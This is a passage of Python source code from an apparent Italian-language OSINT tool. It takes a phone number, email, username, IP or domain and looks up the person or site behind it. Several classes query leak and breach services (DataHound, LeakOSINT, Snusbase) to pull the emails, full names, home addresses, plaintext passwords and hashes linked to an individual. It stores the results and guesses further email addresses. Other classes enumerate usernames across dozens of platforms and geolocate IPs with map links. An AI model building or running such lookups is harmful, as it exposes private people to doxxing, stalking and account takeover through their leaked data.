                            "location": data.get("location", "N/A"),
                            "line_type": data.get("line_type", "N/A")
                        }
                        result["data"]["sources"].append("Numverify")
            except Exception as e:
                self.logger.debug(f"Numverify error: {e}")
            try:
                headers = {"X-API-Key": self.config.get_api_key("datahound"), "Content-Type": "application/json"}
                data = await client.get("https://datahound.tools/api/phone", params={"number": phone}, headers=headers)
                if data and data.get("status") == "found":
                    results = data.get("results", {})
                    db_leaks = results.get("database_leaks", {})
                    leaks = db_leaks.get("structured_phone_leaks", [])
                    for leak in leaks:
                        if leak.get("email"):
                            email = leak["email"].strip().lower()
                            if email and EmailValidator.validate(email):
                                if email not in result["data"]["emails_found"]:
                                    result["data"]["emails_found"].append(email)
                                    self.config.save_to_database("phone_data", {
                                        "phone": phone, "email": email, "full_name": leak.get("full_name"),
                                        "address": leak.get("address"), "carrier": results.get("metadata", {}).get("carrier"),
                                        "country": results.get("metadata", {}).get("country"), "source": "DataHound"
                                    })
                        if leak.get("full_name"):
                            name = leak["full_name"].strip()
                            if name and name not in result["data"]["names_found"]:
                                result["data"]["names_found"].append(name)
                        if leak.get("address"):
                            addr = leak["address"].strip()
                            if addr and addr not in result["data"]["addresses_found"]:
                                result["data"]["addresses_found"].append(addr)
                    cnam = results.get("cnam")
                    if cnam and cnam not in ["Не найдено", "Not found", ""]:
                        if cnam not in result["data"]["names_found"]:
                            result["data"]["names_found"].append(cnam)
                    metadata = results.get("metadata", {})
                    if not result["data"]["carrier_info"]:
                        result["data"]["carrier_info"] = {
                            "carrier": metadata.get("carrier", "N/A"),
                            "country": metadata.get("country", "N/A"),
                            "formatted": metadata.get("formatted", phone)
                        }
                    result["data"]["sources"].append("DataHound")
            except Exception as e:
                self.logger.error(f"DataHound error: {e}")
            try:
                leak_key = self.config.get_api_key("leakosint")
                data = await client.get("https://server.leakosint.com/", params={"token": leak_key, "request": phone, "lang": "en"})
                if data and isinstance(data, dict):
                    if "List" in data and isinstance(data["List"], list):
                        for entry in data["List"]:
                            if entry.get("Email"):
                                email = entry["Email"].strip().lower()
                                if EmailValidator.validate(email):
                                    if email not in result["data"]["emails_found"]:
                                        result["data"]["emails_found"].append(email)
                                        self.config.save_to_database("phone_data", {
                                            "phone": phone, "email": email, "full_name": entry.get("Name") or entry.get("FullName"),
                                            "source": "LeakOSINT"
                                        })
                            if entry.get("Name"):
                                name = entry["Name"].strip()
                                if name and name not in result["data"]["names_found"]:
                                    result["data"]["names_found"].append(name)
                            if entry.get("FullName"):
                                name = entry["FullName"].strip()
                                if name and name not in result["data"]["names_found"]:
                                    result["data"]["names_found"].append(name)
                    result["data"]["sources"].append("LeakOSINT")
            except Exception as e:
                self.logger.error(f"LeakOSINT error: {e}")
        if result["data"]["names_found"]:
            result["data"]["possible_emails"] = self._generate_possible_emails(result["data"]["names_found"], phone)
        result["data"]["social_profiles"] = self._generate_social_links(phone)
        result["data"]["stats"] = {
            "emails_confirmed": len(result["data"]["emails_found"]),
            "emails_possible": len(result["data"]["possible_emails"]),
            "names_found": len(result["data"]["names_found"]),
            "addresses_found": len(result["data"]["addresses_found"]),
            "sources_checked": len(result["data"]["sources"]),
            "private_db_entries": len(private_results)
        }
        return result
    
    def _generate_possible_emails(self, names: List[str], phone: str) -> List[str]:
        possible = []
        domains = ["gmail.com", "yahoo.com", "outlook.com", "hotmail.com", "icloud.com", "live.com"]
        for full_name in names[:2]:
            parts = full_name.lower().replace(".", "").replace("-", "").split()
            if len(parts) >= 2:
                first = parts[0]
                last = parts[-1]
                patterns = [f"{first}.{last}", f"{first}{last}", f"{first[0]}{last}", f"{last}.{first}", f"{first}_{last}"]
                for pattern in patterns:
                    for domain in domains[:3]:
                        email = f"{pattern}@{domain}"
                        if email not in possible:
                            possible.append(email)
                            if len(possible) >= 15:
                                return possible
        return possible
    
    def _generate_social_links(self, phone: str) -> List[Dict[str, str]]:
        return [
            {"platform": "WhatsApp", "url": f"https://wa.me/{phone}", "method": "Direct"},
            {"platform": "Telegram", "url": f"https://t.me/+{phone}", "method": "Direct"},
            {"platform": "Viber", "url": f"viber://chat?number=%2B{phone}", "method": "Direct"},
            {"platform": "Facebook", "url": f"https://www.facebook.com/search/top?q={phone}", "method": "Search"},
            {"platform": "Instagram", "url": f"https://www.instagram.com/explore/tags/{phone}/", "method": "Search"},
            {"platform": "LinkedIn", "url": f"https://www.linkedin.com/search/results/all/?keywords={phone}", "method": "Search"},
        ]

class PhoneService:
    def __init__(self, config):
        self.config = config
        self.logger = logging.getLogger("osint_tool")
    async def search(self, phone: str) -> Dict[str, Any]:
        result = {"status": "success", "phone": phone, "data": {}}
        private_data = self.config.query_database("phone", phone)
        if private_data:
            result["data"]["private_database"] = private_data
        async with HTTPClient(timeout=self.config.DEFAULT_TIMEOUT) as client:
            try:
                headers = {"X-API-Key": self.config.get_api_key("datahound"), "Content-Type": "application/json"}
                data = await client.get("https://datahound.tools/api/phone", params={"number": phone}, headers=headers)
                result["data"]["datahound"] = data
            except Exception as e:
                self.logger.error(f"Errore DataHound: {e}")
                result["data"]["datahound_error"] = str(e)
        result["data"]["social_links"] = {
            "whatsapp": f"https://wa.me/{phone}",
            "telegram": f"https://t.me/+{phone}",
            "viber": f"viber://chat?number=%2B{phone}",
        }
        return result

class IPService:
    def __init__(self, config):
        self.config = config
        self.logger = logging.getLogger("osint_tool")
    async def search(self, ip: str) -> Dict[str, Any]:
        result = {"status": "success", "ip": ip, "data": {}}
        async with HTTPClient() as client:
            try:
                data = await client.get(f"http://ip-api.com/json/{ip}?lang=it")
                result["data"]["ip_api"] = data
            except Exception as e:
                result["data"]["ip_api_error"] = str(e)
            try:
                data = await client.get(f"https://ipapi.co/{ip}/json/")
                result["data"]["ipapi_co"] = data
            except Exception as e:
                result["data"]["ipapi_co_error"] = str(e)
        return result

class EmailService:
    def __init__(self, config):
        self.config = config
        self.logger = logging.getLogger("osint_tool")
    async def search(self, email: str) -> Dict[str, Any]:
        result = {"status": "success", "email": email, "data": {}}
        private_data = self.config.query_database("email", email)
        if private_data:
            result["data"]["private_database"] = private_data
        async with HTTPClient() as client:
            try:
                data = await client.get(f"https://haveibeenpwned.com/api/v3/breachedaccount/{email}", headers={"User-Agent": "OSINT-Tool"})
                if data:
                    result["data"]["breaches"] = data
                    result["data"]["total_breaches"] = len(data) if isinstance(data, list) else 0
            except Exception as e:
                result["data"]["error"] = str(e)
        return result

class UsernameOSINTService:
    PLATFORMS = {
        "Instagram": "https://www.instagram.com/{}",
        "Twitter/X": "https://twitter.com/{}",
        "Facebook": "https://www.facebook.com/{}",
        "TikTok": "https://www.tiktok.com/@{}",
        "LinkedIn": "https://www.linkedin.com/in/{}",
        "Pinterest": "https://www.pinterest.com/{}",
        "Reddit": "https://www.reddit.com/user/{}",
        "Snapchat": "https://www.snapchat.com/add/{}",
        "Tumblr": "https://{}.tumblr.com",
        "GitHub": "https://github.com/{}",
        "GitLab": "https://gitlab.com/{}",
        "Bitbucket": "https://bitbucket.org/{}",
        "StackOverflow": "https://stackoverflow.com/users/{}",
        "Replit": "https://replit.com/@{}",
        "CodePen": "https://codepen.io/{}",
        "Steam": "https://steamcommunity.com/id/{}",
        "Twitch": "https://www.twitch.tv/{}",
        "Discord": "https://discordapp.com/users/{}",
        "Roblox": "https://www.roblox.com/users/profile?username={}",
        "YouTube": "https://www.youtube.com/@{}",
        "Medium": "https://medium.com/@{}",
        "DeviantArt": "https://{}.deviantart.com",
        "Behance": "https://www.behance.net/{}",
        "Dribbble": "https://dribbble.com/{}",
        "SoundCloud": "https://soundcloud.com/{}",
        "Spotify": "https://open.spotify.com/user/{}",
        "AngelList": "https://angel.co/u/{}",
        "About.me": "https://about.me/{}",
        "Gravatar": "https://gravatar.com/{}",
        "HackerNews": "https://news.ycombinator.com/user?id={}",
        "Quora": "https://www.quora.com/profile/{}",
        "Patreon": "https://www.patreon.com/{}",
        "Keybase": "https://keybase.io/{}",
        "VK": "https://vk.com/{}",
        "OK.ru": "https://ok.ru/{}",
        "Telegram": "https://t.me/{}",
        "Flickr": "https://www.flickr.com/people/{}",
        "SlideShare": "https://www.slideshare.net/{}",
        "Scribd": "https://www.scribd.com/{}",
        "Archive.org": "https://archive.org/details/@{}",
    }
    def __init__(self, config):
        self.config = config
        self.logger = logging.getLogger("osint_tool")
    async def search(self, username: str) -> Dict[str, Any]:
        result = {"status": "success", "username": username, "data": {"found_on": [], "not_found": [], "errors": [], "total_checked": 0, "total_found": 0}}
        self.logger.info(f"Ricerca username '{username}' su {len(self.PLATFORMS)} piattaforme")
        async with HTTPClient(timeout=10) as client:
            tasks = []
            for platform_name, url_template in self.PLATFORMS.items():
                tasks.append(self._check_platform(client, platform_name, url_template, username))
            results = await asyncio.gather(*tasks, return_exceptions=True)
            for platform_result in results:
                if isinstance(platform_result, Exception):
                    continue
                result["data"]["total_checked"] += 1
                if platform_result["exists"]:
                    result["data"]["found_on"].append(platform_result)
                    result["data"]["total_found"] += 1
                else:
                    result["data"]["not_found"].append(platform_result["platform"])
        self.logger.info(f"Username '{username}': trovato su {result['data']['total_found']}/{result['data']['total_checked']} piattaforme")
        return result
    async def _check_platform(self, client: HTTPClient, platform: str, url_template: str, username: str) -> Dict[str, Any]:
        url = url_template.format(username)
        try:
            async with client.session.head(url, allow_redirects=True, timeout=aiohttp.ClientTimeout(total=8)) as resp:
                exists = resp.status in (200, 301, 302)
                return {"platform": platform, "url": url, "exists": exists, "status_code": resp.status}
        except asyncio.TimeoutError:
            return {"platform": platform, "url": url, "exists": False, "error": "Timeout"}
        except Exception as e:
            return {"platform": platform, "url": url, "exists": False, "error": str(e)}

class DomainOSINTService:
    def __init__(self, config):
        self.config = config
        self.logger = logging.getLogger("osint_tool")
    async def search(self, domain: str) -> Dict[str, Any]:
        result = {"status": "success", "domain": domain, "data": {"whois": {}, "dns_records": {}, "ssl_info": {}, "subdomains": [], "technologies": [], "ip_addresses": [], "security": {}}}
        async with HTTPClient(timeout=15) as client:
            try:
                whois_data = await self._get_whois(client, domain)
                result["data"]["whois"] = whois_data
            except Exception as e:
                self.logger.error(f"Errore WHOIS: {e}")
                result["data"]["whois"] = {"error": str(e)}
            try:
                dns_data = await self._get_dns_records(domain)
                result["data"]["dns_records"] = dns_data
            except Exception as e:
                self.logger.error(f"Errore DNS: {e}")
                result["data"]["dns_records"] = {"error": str(e)}
            try:
                ip_data = await self._resolve_ips(domain)
                result["data"]["ip_addresses"] = ip_data
            except Exception as e:
                self.logger.error(f"Errore IP resolve: {e}")
            try:
                ssl_data = await self._get_ssl_info(domain)
                result["data"]["ssl_info"] = ssl_data
            except Exception as e:
                self.logger.debug(f"SSL info non disponibile: {e}")
            try:
                subdomains = await self._find_subdomains(client, domain)
                result["data"]["subdomains"] = subdomains
            except Exception as e:
                self.logger.error(f"Errore subdomain: {e}")
            try:
                security = await self._check_security_headers(client, domain)
                result["data"]["security"] = security
            except Exception as e:
                self.logger.debug(f"Security headers non disponibili: {e}")
            try:
                tech = await self._detect_technologies(client, domain)
                result["data"]["technologies"] = tech
            except Exception as e:
                self.logger.debug(f"Technologies detection failed: {e}")
        return result
    async def _get_whois(self, client: HTTPClient, domain: str) -> Dict[str, Any]:
        data = await client.get(f"https://www.whoisxmlapi.com/whoisserver/WhoisService?apiKey=at_free&domainName={domain}&outputFormat=json")
        if data and "WhoisRecord" in data:
            whois = data["WhoisRecord"]
            return {
                "registrar": whois.get("registrarName", "N/A"),
                "created_date": whois.get("createdDate", "N/A"),
                "expires_date": whois.get("expiresDate", "N/A"),
                "updated_date": whois.get("updatedDate", "N/A"),
                "name_servers": whois.get("nameServers", {}).get("hostNames", []),
                "registrant": whois.get("registrant", {}).get("organization", "N/A")
            }
        return {"error": "WHOIS data not available"}
    async def _get_dns_records(self, domain: str) -> Dict[str, Any]:
        try:
            import dns.resolver
        except ImportError:
            return {"error": "dnspython not installed"}
        records = {}
        record_types = ['A', 'AAAA', 'MX', 'TXT', 'NS', 'CNAME', 'SOA']
        for record_type in record_types:
            try:
                answers = dns.resolver.resolve(domain, record_type)
                records[record_type] = [str(rdata) for rdata in answers]
            except Exception:
                records[record_type] = []
        return records
    async def _resolve_ips(self, domain: str) -> List[str]:
        try:
            import dns.resolver
            answers = dns.resolver.resolve(domain, 'A')
            return [str(rdata) for rdata in answers]
        except Exception:
            return []
    async def _get_ssl_info(self, domain: str) -> Dict[str, Any]:
        try:
            context = ssl.create_default_context()
            with socket.create_connection((domain, 443), timeout=5) as sock:
                with context.wrap_socket(sock, server_hostname=domain) as ssock:
                    cert = ssock.getpeercert()
                    return {
                        "issuer": dict(x[0] for x in cert['issuer']),
                        "subject": dict(x[0] for x in cert['subject']),
                        "version": cert['version'],
                        "valid_from": cert['notBefore'],
                        "valid_until": cert['notAfter'],
                        "san": cert.get('subjectAltName', [])
                    }
        except Exception as e:
            return {"error": str(e)}
    async def _find_subdomains(self, client: HTTPClient, domain: str) -> List[str]:
        try:
            data = await client.get(f"https://crt.sh/?q=%.{domain}&output=json")
            if data and isinstance(data, list):
                subdomains = set()
                for entry in data:
                    name = entry.get("name_value", "")
                    if name:
                        for sub in name.split('\n'):
                            sub = sub.strip().replace('*', '')
                            if sub and sub.endswith(domain):
                                subdomains.add(sub)
                return sorted(list(subdomains))[:50]
        except Exception:
            pass
        return []
    async def _check_security_headers(self, client: HTTPClient, domain: str) -> Dict[str, Any]:
        try:
            async with client.session.get(f"https://{domain}", timeout=aiohttp.ClientTimeout(total=10)) as resp:
                headers = resp.headers
                return {
                    "strict_transport_security": headers.get("Strict-Transport-Security", "Not Set"),
                    "content_security_policy": headers.get("Content-Security-Policy", "Not Set"),
                    "x_frame_options": headers.get("X-Frame-Options", "Not Set"),
                    "x_content_type_options": headers.get("X-Content-Type-Options", "Not Set"),
                    "x_xss_protection": headers.get("X-XSS-Protection", "Not Set"),
                    "referrer_policy": headers.get("Referrer-Policy", "Not Set")
                }
        except Exception:
            return {}
    async def _detect_technologies(self, client: HTTPClient, domain: str) -> List[str]:
        technologies = []
        try:
            async with client.session.get(f"https://{domain}", timeout=aiohttp.ClientTimeout(total=10)) as resp:
                html = await resp.text()
                headers = resp.headers
                if "Server" in headers:
                    technologies.append(f"Server: {headers['Server']}")
                if "wp-content" in html or "wordpress" in html.lower():
                    technologies.append("WordPress")
                if "joomla" in html.lower():
                    technologies.append("Joomla")
                if "drupal" in html.lower():
                    technologies.append("Drupal")
                if "react" in html.lower():
                    technologies.append("React")
                if "angular" in html.lower():
                    technologies.append("Angular")
                if "vue" in html.lower():
                    technologies.append("Vue.js")
                if "google-analytics" in html or "gtag" in html:
                    technologies.append("Google Analytics")
                if "cloudflare" in html.lower():
                    technologies.append("Cloudflare")
        except Exception:
            pass
        return technologies if technologies else ["Detection failed"]

class PrivateDatabaseService:
    def __init__(self, config):
        self.config = config
        self.logger = logging.getLogger("osint_tool")
    async def search_comprehensive(self, query: str, query_type: str = "auto") -> Dict[str, Any]:
        result = {"status": "success", "query": query, "query_type": query_type, "data": {"phone_leaks": [], "email_leaks": [], "username_leaks": [], "password_leaks": [], "ip_leaks": [], "social_profiles": [], "geolocation_data": [], "total_records": 0}}
        if query_type == "auto":
            if PhoneValidator.validate(query):
                query_type = "phone"
            elif EmailValidator.validate(query):
                query_type = "email"
            elif IPValidator.validate(query):
                query_type = "ip"
            else:
                query_type = "username"
        db_results = self._query_local_database(query, query_type)
        if db_results:
            result["data"]["total_records"] += len(db_results)
            for record in db_results:
                if query_type == "phone":
                    result["data"]["phone_leaks"].append(record)
                elif query_type == "email":
                    result["data"]["email_leaks"].append(record)
                    if record.get("password_hash"):
                        result["data"]["password_leaks"].append({"email": record.get("email"), "hash": record.get("password_hash"), "source": record.get("source")})
                elif query_type == "username":
                    result["data"]["username_leaks"].append(record)
        await self._search_leak_apis(query, query_type, result)
        self._generate_social_links(query, query_type, result)
        await self._search_geolocation(query, query_type, result)
        return result
    def _query_local_database(self, query: str, query_type: str) -> List[Dict[str, Any]]:
        try:
            conn = sqlite3.connect(self.config.DATABASE_FILE)
            conn.row_factory = sqlite3.Row
            cursor = conn.cursor()
            if query_type == "phone":
                cursor.execute('SELECT * FROM phone_data WHERE phone LIKE ? OR email LIKE ? OR full_name LIKE ?', (f'%{query}%', f'%{query}%', f'%{query}%'))
            elif query_type == "email":
                cursor.execute('SELECT * FROM email_data WHERE email = ?', (query,))
            elif query_type == "username":
                cursor.execute('SELECT * FROM username_data WHERE username = ?', (query,))
            elif query_type == "ip":
                cursor.execute('SELECT * FROM email_data WHERE breaches LIKE ? UNION SELECT * FROM phone_data WHERE address LIKE ?', (f'%{query}%', f'%{query}%'))
            results = [dict(row) for row in cursor.fetchall()]
            conn.close()
            return results
        except Exception as e:
            self.logger.error(f"Errore query database locale: {e}")
            return []
    async def _search_leak_apis(self, query: str, query_type: str, result: Dict[str, Any]):
        try:
            async with HTTPClient() as client:
                snusbase_key = self.config.get_api_key("snusbase")
                if snusbase_key:
                    headers = {"Authorization": f"Bearer {snusbase_key}"}
                    search_term = ""
                    if query_type == "email":
                        search_term = f"email:{query}"
                    elif query_type == "username":
                        search_term = f"username:{query}"
                    elif query_type == "phone":
                        search_term = f"phone:{query}"
                    elif query_type == "ip":
                        search_term = f"ip:{query}"
                    if search_term:
                        data = await client.post("https://api.snusbase.com/data/search", headers=headers, json={"terms": [search_term], "types": ["email", "username", "password"]})
                        if data and data.get("results"):
                            for entry in data["results"]:
                                leak_data = {"email": entry.get("email"), "username": entry.get("username"), "password": entry.get("password"), "hashed_password": entry.get("hash"), "ip_address": entry.get("ip"), "source": "Snusbase", "database": entry.get("database")}
                                if entry.get("email"):
                                    result["data"]["email_leaks"].append(leak_data)
                                if entry.get("password"):
                                    result["data"]["password_leaks"].append(leak_data)
                                if entry.get("ip"):
                                    result["data"]["ip_leaks"].append(leak_data)
                                result["data"]["total_records"] += 1
                if query_type == "email":
                    try:
                        data = await client.get(f"https://haveibeenpwned.com/api/v3/breachedaccount/{query}", headers={"User-Agent": "OSINT-Tool-Private"})
                        if data and isinstance(data, list):
                            for breach in data:
                                result["data"]["email_leaks"].append({"email": query, "breach_name": breach.get("Name"), "breach_date": breach.get("BreachDate"), "data_classes": breach.get("DataClasses", []), "source": "HaveIBeenPwned"})
                                result["data"]["total_records"] += 1
                    except Exception:
                        pass
        except Exception as e:
            self.logger.debug(f"Leak API search error: {e}")
    def _generate_social_links(self, query: str, query_type: str, result: Dict[str, Any]):
        if query_type == "phone":
            result["data"]["social_profiles"] = [
                {"platform": "WhatsApp", "url": f"https://wa.me/{query}", "method": "Direct"},
                {"platform": "Telegram", "url": f"https://t.me/+{query}", "method": "Direct"},
                {"platform": "Facebook Search", "url": f"https://www.facebook.com/search/top?q={query}", "method": "Search"},
                {"platform": "Instagram Search", "url": f"https://www.instagram.com/explore/tags/{query}/", "method": "Search"},
            ]
        elif query_type == "email":
            username = query.split('@')[0] if '@' in query else query
            result["data"]["social_profiles"] = [
                {"platform": "Google", "url": f"https://www.google.com/search?q={query}", "method": "Search"},
                {"platform": "Facebook Email Search", "url": f"https://www.facebook.com/search/top?q={query}", "method": "Search"},
                {"platform": "LinkedIn Email Search", "url": f"https://www.linkedin.com/search/results/all/?keywords={query}", "method": "Search"},
            ]
            if username != query:
                result["data"]["social_profiles"].extend([
                    {"platform": "Instagram", "url": f"https://www.instagram.com/{username}/", "method": "Direct"},
                    {"platform": "Twitter", "url": f"https://twitter.com/{username}", "method": "Direct"},
                    {"platform": "GitHub", "url": f"https://github.com/{username}", "method": "Direct"},
                ])
        elif query_type == "username":
            result["data"]["social_profiles"] = [
                {"platform": "Instagram", "url": f"https://www.instagram.com/{query}/", "method": "Direct"},
                {"platform": "Twitter", "url": f"https://twitter.com/{query}", "method": "Direct"},
                {"platform": "GitHub", "url": f"https://github.com/{query}", "method": "Direct"},
                {"platform": "Facebook", "url": f"https://www.facebook.com/{query}", "method": "Direct"},
                {"platform": "Reddit", "url": f"https://www.reddit.com/user/{query}", "method": "Direct"},
                {"platform": "YouTube", "url": f"https://www.youtube.com/@{query}", "method": "Direct"},
            ]
    async def _search_geolocation(self, query: str, query_type: str, result: Dict[str, Any]):
        try:
            async with HTTPClient() as client:
                if query_type == "ip":
                    data = await client.get(f"http://ip-api.com/json/{query}")
                    if data and data.get("status") == "success":
                        result["data"]["geolocation_data"].append({"ip": query, "country": data.get("country"), "country_code": data.get("countryCode"), "region": data.get("regionName"), "city": data.get("city"), "zip": data.get("zip"), "lat": data.get("lat"), "lon": data.get("lon"), "timezone": data.get("timezone"), "isp": data.get("isp"), "org": data.get("org"), "as": data.get("as"), "source": "IP-API"})
                elif query_type == "phone":
                    clean_phone = PhoneValidator.normalize(query)
                    country_code = clean_phone[:3] if len(clean_phone) > 3 else clean_phone
                    country_codes = {"1": "USA/Canada","44": "UK","33": "France","49": "Germany","39": "Italy","34": "Spain","7": "Russia","86": "China","91": "India","81": "Japan","82": "South Korea","61": "Australia","55": "Brazil"}
                    for code, country in country_codes.items():
                        if clean_phone.startswith(code):
                            result["data"]["geolocation_data"].append({"phone": query, "country_code": code, "country": country, "source": "Phone Prefix"})
                            break
        except Exception as e:
            self.logger.debug(f"Geolocation search error: {e}")

# ============================================================================
# IP GEOLOCATION SERVICE (Coordinate + Mappa)
# ============================================================================
class IPGeolocationService:
    def __init__(self, config):
        self.config = config
        self.logger = logging.getLogger("osint_tool.ipgeo")
    async def locate_ip(self, ip: str) -> Dict[str, Any]:
        logger.info(f"Geolocalizzazione IP: {ip}")
        if not IPValidator.validate(ip):
            return {"status": "error", "error": f"IP non valido: {ip}", "hint": "Formato corretto: 192.168.1.1"}
        services = [self._check_ip_api, self._check_ipinfo, self._check_abstractapi, self._check_ipstack]
        for service in services:
            try:
                data = await service(ip)
                if data and data.get("success", True):
                    if data.get('lat') and data.get('lon'):
                        data['maps_url'] = f"https://maps.google.com/?q={data['lat']},{data['lon']}"
                        data['osm_url'] = f"https://www.openstreetmap.org/?mlat={data['lat']}&mlon={data['lon']}"
                    return {"status": "success", "ip": ip, "data": data}
            except Exception as e:
                logger.debug(f"Servizio fallito: {e}")
                continue
        return {"status": "error", "error": "Impossibile geolocalizzare l'IP", "ip": ip}
    async def _check_ip_api(self, ip: str) -> Dict[str, Any]:
        async with aiohttp.ClientSession() as session:
            async with session.get(f"http://ip-api.com/json/{ip}?fields=66846719&lang=it") as resp:
                if resp.status == 200:
                    data = await resp.json()
                    if data.get("status") == "success":
                        return {"country": data.get("country"), "country_code": data.get("countryCode"), "region": data.get("regionName"), "city": data.get("city"), "zip": data.get("zip"), "lat": data.get("lat"), "lon": data.get("lon"), "isp": data.get("isp"), "org": data.get("org"), "as": data.get("as"), "timezone": data.get("timezone"), "success": True, "source": "ip-api.com"}
        return {}
    async def _check_ipinfo(self, ip: str) -> Dict[str, Any]:
        async with aiohttp.ClientSession() as session:
            async with session.get(f"https://ipinfo.io/{ip}/json") as resp:
                if resp.status == 200:
                    data = await resp.json()
                    lat, lon = None, None
                    if data.get('loc'):
                        parts = data['loc'].split(',')
                        if len(parts) == 2:
                            lat, lon = parts
                    return {"country": data.get("country"), "region": data.get("region"), "city": data.get("city"), "lat": lat, "lon": lon, "org": data.get("org"), "postal": data.get("postal"), "timezone": data.get("timezone"), "success": True, "source": "ipinfo.io"}
        return {}
    async def _check_abstractapi(self, ip: str) -> Dict[str, Any]:
        api_key = self.config.get_api_key("abstractapi")
        if not api_key:
            return {}
        async with aiohttp.ClientSession() as session:
            async with session.get(f"https://ipgeolocation.abstractapi.com/v1/?api_key={api_key}&ip_address={ip}") as resp:
                if resp.status == 200:
                    data = await resp.json()
                    return {"country": data.get("country"), "country_code": data.get("country_code"), "region": data.get("region"), "city": data.get("city"), "lat": data.get("latitude"), "lon": data.get("longitude"), "isp": data.get("connection", {}).get("isp_name"), "timezone": data.get("timezone", {}).get("name"), "success": True, "source": "abstractapi.com"}
        return {}
    async def _check_ipstack(self, ip: str) -> Dict[str, Any]:
        api_key = self.config.get_api_key("ipqs")
        if not api_key:
            return {}
        async with aiohttp.ClientSession() as session:
            async with session.get(f"http://api.ipstack.com/{ip}?access_key={api_key}") as resp:
                if resp.status == 200:
                    data = await resp.json()
                    if data.get("success") is not True:
                        return {"country": data.get("country_name"), "country_code": data.get("country_code"), "region": data.get("region_name"), "city": data.get("city"), "lat": data.get("latitude"), "lon": data.get("longitude"), "zip": data.get("zip"), "success": True, "source": "ipstack.com"}
        return {}

# ============================================================================
# REMOTE SCREEN CONTROL (Con consenso)
# ============================================================================
class RemoteScreenControl:
    def __init__(self):
        self.logger = logging.getLogger("osint_tool.remote")
        self.active_sessions = {}
    async def request_screenshot(self, target_info: Dict[str, Any]) -> Dict[str, Any]:
        self.logger.info("Avvio richiesta screenshot con consenso")
        session_id = self._generate_session_id()
        consent_url = f"http://localhost:3000/consent/{session_id}"
        instructions = f"""
        ╔══════════════════════════════════════════╗
        ║    RICHIESTA SCHERMO REMOTO (CONSENSO)   ║
        ╚══════════════════════════════════════════╝
        Codice Sessione: {session_id}
        Durata: 5 minuti
        ISTRUZIONI PER L'AMICO:
        1. Condividi questo link: {consent_url}
        2. L'amico clicca 'ACCETTO'
        3. Attendi conferma
        ⚠️  IMPORTANTE: Richiede CONSENSO ESPLICITO
        """
        print(instructions)
        confirm = input("\n[?] L'amico ha dato consenso? (s/n): ").lower().strip()
        if confirm != 's':
            return {"status": "cancelled", "reason": "Consenso non dato"}
        screenshot_data = await self._simulate_capture(session_id)
        return {"status": "success", "session_id": session_id, "consent_given": True, "screenshots": screenshot_data, "note": "Operazione eseguita con consenso esplicito"}
    def _generate_session_id(self) -> str:
        import secrets, string
        alphabet = string.ascii_letters + string.digits
        return ''.join(secrets.choice(alphabet) for _ in range(12))
    async def _simulate_capture(self, session_id: str) -> List[str]:
        await asyncio.sleep(2)
        return [f"screenshot_{session_id}_1.png", f"screenshot_{session_id}_2.png"]

# ============================================================================
# DISPLAY CLASS (UI)
# ============================================================================
class Display:
    BANNER = """
 ████████╗██╗██╗     ██╗     ██╗   ██╗    ██████╗ ███████╗██╗███╗   ██╗████████╗
 ╚══██╔══╝██║██║     ██║     ██║   ██║    ██╔══██╗██╔════╝██║████╗  ██║╚══██╔══╝
    ██║   ██║██║     ██║     ██║   ██║    ██████╔╝█████╗  ██║██╔██╗ ██║   ██║   
    ██║   ██║██║     ██║     ██║   ██║    ██╔══██╗██╔══╝  ██║██║╚██╗██║   ██║   
    ██║   ██║███████╗███████╗╚██████╔╝    ██║  ██║███████╗██║██║ ╚████║   ██║   
    ╚═╝   ╚═╝╚══════╝╚══════╝ ╚═════╝     ╚═╝  ╚═╝╚══════╝╚═╝╚═╝  ╚═══╝   ╚═╝   
                         TILLU OSINT TOOL
"""
    def clear(self):
        System.Clear()
    def header(self):
        # self.clear()   # disabled to avoid blinking
        print(Colorate.Horizontal(Colors.cyan_to_blue, Center.XCenter(self.BANNER)))
    def print_gradient(self, text: str):
        print(Colorate.Horizontal(Colors.cyan_to_blue, text))
    def info(self, message: str):
        self.print_gradient(f"\n  ℹ️  {message}")
    def success(self, message: str):
        self.print_gradient(f"\n  ✅ {message}")
    def error(self, message: str):
        print(Colorate.Color(Colors.red, f"\n  ❌ {message}"))
    def warning(self, message: str):
        print(Colorate.Color(Colors.yellow, f"\n  ⚠️  {message}"))
    def separator(self):
        self.print_gradient("  " + "═" * 80)
    def section(self, title: str):
        self.separator()
        self.print_gradient(f"  {title}")
        self.separator()
    def json_output(self, data: Dict[str, Any]):
        self.section("📄 JSON COMPLETO")
        self.print_gradient(json.dumps(data, ensure_ascii=False, indent=2))
    def email_from_phone_result(self, result: Dict[str, Any]):
        if result["status"] != "success":
            self.error(result.get("error", "Errore"))
            return
        data = result.get("data", {})
        stats = data.get("stats", {})
        self.section(f"📞 RICERCA TELEFONO: {result['phone']}")
        self.print_gradient(f"\n  📊 DATABASE CONTROLLATI: {stats.get('sources_checked', 0)}")
        sources = data.get("sources", [])
        if sources:
            self.print_gradient(f"  Fonti: {', '.join(sources)}")
        print()
        emails = data.get("emails_found", [])
        if emails:
            self.section(f"✅ EMAIL TROVATE ({len(emails)})")
            for idx, email in enumerate(emails, 1):
                self.print_gradient(f"  {idx}. {email}")
        else:
            self.warning("❌ Nessuna email trovata")
        print()
        names = data.get("names_found", [])
        if names:
            self.section(f"👤 NOMI TROVATI ({len(names)})")
            for idx, name in enumerate(names, 1):
                self.print_gradient(f"  {idx}. {name}")
        print()
        addresses = data.get("addresses_found", [])
        if addresses:
            self.section(f"📍 INDIRIZZI ({len(addresses)})")
            for idx, addr in enumerate(addresses, 1):
                self.print_gradient(f"  {idx}. {addr}")
        print()
        possible = data.get("possible_emails", [])
        if possible and names:
            self.section(f"💡 EMAIL POSSIBILI ({len(possible)})")
            for idx, email in enumerate(possible[:10], 1):
                self.print_gradient(f"  {idx}. {email}")
        print()
        carrier = data.get("carrier_info", {})
        if carrier and carrier.get("carrier"):
            self.section("📱 INFORMAZIONI CARRIER")
            self.print_gradient(f"  Operatore:    {carrier.get('carrier', 'N/A')}")
            self.print_gradient(f"  Paese:        {carrier.get('country', 'N/A')}")
            self.print_gradient(f"  Codice Paese: {carrier.get('country_code', 'N/A')}")
            self.print_gradient(f"  Tipo linea:   {carrier.get('line_type', 'N/A')}")
            self.print_gradient(f"  Località:     {carrier.get('location', 'N/A')}")
        print()
        social = data.get("social_profiles", [])
        if social:
            self.section("📱 LINK SOCIAL MEDIA")
            for profile in social:
                method = profile.get("method", "")
                icon = "🔗" if method == "Direct" else "🔍"
                self.print_gradient(f"  {icon} {profile['platform'].ljust(12)} → {profile['url']}")
        print()
        self.json_output(result)
    def phone_result(self, result: Dict[str, Any]):
        if result["status"] != "success":
            self.error(result.get("error", "Errore"))
